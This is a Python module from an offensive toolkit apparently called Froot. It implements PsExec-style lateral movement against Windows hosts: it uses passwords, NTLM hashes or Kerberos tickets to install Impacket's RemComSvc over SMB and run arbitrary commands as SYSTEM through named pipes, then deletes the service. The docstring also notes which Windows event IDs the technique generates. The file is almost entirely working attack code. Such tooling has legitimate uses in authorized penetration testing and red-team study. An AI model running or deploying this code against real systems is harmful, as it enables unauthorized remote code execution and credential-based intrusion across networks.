"""PSEXEC-style command execution (lateral.psexec, DESIGN.md §9 P2 "lateral
movement v1"). Installs Impacket's own RemComSvc (impacket.examples.
remcomsvc/serviceinstall — the same helper Impacket's own psexec.py and
secretsdump.py's "exec a command and grab the hashes" paths build on) as a
real Windows service, drives its three named pipes (stdin/stdout/stderr)
over fresh SMB connections, runs exactly one command, then uninstalls the
service. One-shot (not an interactive REPL) — see cli/shells.py for why
Froot's interactive shells don't live under modules/.

Runs as SYSTEM (RemComSvc is a service), unlike wmiexec/dcomexec which run
as the authenticated user — the same tradeoff Impacket's own psexec.py vs.
wmiexec.py documents, and noisier (a real service gets created/started/
deleted, each a 7045/7036 event).
"""
from __future__ import annotations

import os
import random
import string
import time
from dataclasses import dataclass
from threading import Thread
from typing import Optional

from froot.domains.ad.proto.auth import AuthContext

try:
    from impacket import smb
    from impacket.dcerpc.v5 import transport
    from impacket.examples import remcomsvc, serviceinstall
    from impacket.smbconnection import SMBConnection
    from impacket.structure import Structure
except ImportError:  # pragma: no cover - exercised only when impacket is absent
    transport = serviceinstall = remcomsvc = SMBConnection = Structure = smb = None


class PsexecError(Exception):
    pass


@dataclass
class ExecResult:
    output: str
    error_code: int
    return_code: int


if Structure is not None:  # guarded: Structure is None only when impacket is missing

    class _RemComMessage(Structure):
        structure = (
            ("Command", '4096s=""'),
            ("WorkingDir", '260s=""'),
            ("Priority", "<L=0x20"),
            ("ProcessID", "<L=0x01"),
            ("Machine", '260s=""'),
            ("NoWait", "<L=0"),
        )

    class _RemComResponse(Structure):
        structure = (
            ("ErrorCode", "<L=0"),
            ("ReturnCode", "<L=0"),
        )

RemComSTDOUT = "RemCom_stdout"
RemComSTDIN = "RemCom_stdin"
RemComSTDERR = "RemCom_stderr"


class _PipeReader(Thread):
    """Drains one RemCom stdout/stderr named pipe into `buffer` on its own
    SMB connection, the same way Impacket's own psexec.py Pipes subclasses
    do — RemCom writes to these continuously while the remote process runs,
    so something has to keep draining them or the process-side write blocks
    once the pipe buffer fills. Daemon thread: on a one-shot exec, nothing
    waits on it past a short join() in PsexecClient.exec()."""

    def __init__(self, rpctransport, pipe: str, buffer: list) -> None:
        super().__init__(daemon=True)
        self._rpctransport = rpctransport
        self._pipe = pipe
        self._buffer = buffer

    def run(self) -> None:
        try:
            base = self._rpctransport.get_smb_connection()
            server = SMBConnection(
                base.getRemoteName(), base.getRemoteHost(),
                sess_port=self._rpctransport.get_dport(), preferredDialect=base.getDialect(),
            )
            user, passwd, domain, lm, nt, aes_key, tgt, tgs = self._rpctransport.get_credentials()
            if self._rpctransport.get_kerberos():
                server.kerberosLogin(
                    user, passwd, domain, lm, nt, aes_key,
                    kdcHost=self._rpctransport.get_kdcHost(), TGT=tgt, TGS=tgs,
                )
            else:
                server.login(user, passwd, domain, lm, nt)
            tid = server.connectTree("IPC$")
            server.waitNamedPipe(tid, self._pipe)
            fid = server.openFile(tid, self._pipe, smb.FILE_READ_DATA, creationOption=0x40, fileAttributes=0x80)
            server.setTimeout(1000000)
            while True:
                data = server.readFile(tid, fid, 0, 1024)
                if not data:
                    break
                self._buffer.append(data)
        except Exception:
            pass  # the pipe closing when the remote process exits looks like any other read error here


class PsexecClient:
    def __init__(self, target: str, auth: AuthContext, *, port: int = 445, service_name: Optional[str] = None) -> None:
        if transport is None:
            raise PsexecError("the 'impacket' package is required for exec support — pip install impacket")
        self.target = target
        self.auth = auth
        self.port = port
        self.service_name = service_name
        self._rpctransport = None
        self._smb = None

    def connect(self) -> "PsexecClient":
        host = self.auth.dc_ip or self.target
        self._rpctransport = transport.DCERPCTransportFactory(rf"ncacn_np:{host}[\pipe\svcctl]")
        self._rpctransport.set_dport(self.port)
        self._rpctransport.setRemoteHost(host)
        if hasattr(self._rpctransport, "set_credentials"):
            self._rpctransport.set_credentials(
                self.auth.username, self.auth.password or "", self.auth.domain,
                self.auth.lm_hash, self.auth.nt_hash_only, self.auth.aes_key or "",
            )
        self._rpctransport.set_kerberos(self.auth.use_kerberos, self.auth.dc_ip)

        dce = self._rpctransport.get_dce_rpc()
        try:
            dce.connect()
        except Exception as exc:
            raise PsexecError(f"SVCCTL connect failed: {exc}") from exc
        # Deliberately not disconnecting `dce` here (unlike smbexec_client.py,
        # which has no further use for its own dce/SCMR handle) — Impacket's
        # own psexec.py never does either: `SMBTransport.disconnect()` zeroes
        # out the transport's *own* SMB connection when it owns it
        # (`self.__smb_connection = 0`), so a premature disconnect() here
        # left get_smb_connection() returning the int 0 instead of a real
        # connection, breaking the setTimeout() call below.

        self._smb = self._rpctransport.get_smb_connection()
        self._smb.setTimeout(100000)
        return self

    def exec(self, command: str) -> ExecResult:
        if self._smb is None:
            raise PsexecError("not connected — call connect() first")

        install = serviceinstall.ServiceInstall(self._smb, remcomsvc.RemComSvc(), self.service_name or "")
        if install.install() is False:
            raise PsexecError("RemComSvc installation failed (need admin share write + SC_MANAGER_CREATE_SERVICE)")

        stdout_buf: list[bytes] = []
        stderr_buf: list[bytes] = []
        error_code = return_code = 0
        try:
            tid = self._smb.connectTree("IPC$")
            fid_main = self._open_pipe(tid, r"\RemCom_communicaton", 0x12019F)

            machine = "".join(random.choice(string.ascii_letters) for _ in range(4))
            pid = os.getpid()
            packet = _RemComMessage()
            packet["Machine"] = machine
            packet["Command"] = command
            packet["ProcessID"] = pid

            stdout_pipe = _PipeReader(self._rpctransport, rf"\{RemComSTDOUT}{machine}{pid}", stdout_buf)
            stderr_pipe = _PipeReader(self._rpctransport, rf"\{RemComSTDERR}{machine}{pid}", stderr_buf)
            stdout_pipe.start()
            stderr_pipe.start()

            self._smb.writeNamedPipe(tid, fid_main, packet.getData())
            # RemComSvc also creates a stdin pipe and (per Impacket's own
            # psexec.py RemoteStdInPipe) blocks internally until something
            # connects to it, before it ever runs the command or replies on
            # the main pipe — without this, readNamedPipe() below hangs
            # forever. There's nothing to actually send (one-shot exec, no
            # interactive input), so connect and immediately close it —
            # that alone unblocks RemComSvc, and closing promptly also
            # signals EOF to any remote read of stdin.
            self._connect_and_close_stdin(tid, rf"\{RemComSTDIN}{machine}{pid}")
            ans = self._smb.readNamedPipe(tid, fid_main, 8)

            stdout_pipe.join(timeout=5)
            stderr_pipe.join(timeout=5)

            if ans:
                reply = _RemComResponse(ans)
                error_code, return_code = reply["ErrorCode"], reply["ReturnCode"]
        finally:
            install.uninstall()

        output = b"".join(stdout_buf + stderr_buf).decode(errors="replace")
        return ExecResult(output=output, error_code=error_code, return_code=return_code)

    def _connect_and_close_stdin(self, tid, pipe: str) -> None:
        try:
            self._smb.waitNamedPipe(tid, pipe)
            fid = self._smb.openFile(
                tid, pipe, smb.FILE_WRITE_DATA | smb.FILE_APPEND_DATA, creationOption=0x40, fileAttributes=0x80,
            )
            self._smb.closeFile(tid, fid)
        except Exception:
            pass  # best-effort — some RemComSvc builds don't wait on this at all

    def _open_pipe(self, tid, pipe: str, access_mask: int):
        tries = 10
        while tries > 0:
            try:
                self._smb.waitNamedPipe(tid, pipe)
                break
            except Exception:
                tries -= 1
                time.sleep(1)
        else:
            raise PsexecError("RemCom communication pipe never became ready")
        return self._smb.openFile(tid, pipe, access_mask, creationOption=0x40, fileAttributes=0x80)

    def close(self) -> None:
        self._smb = None
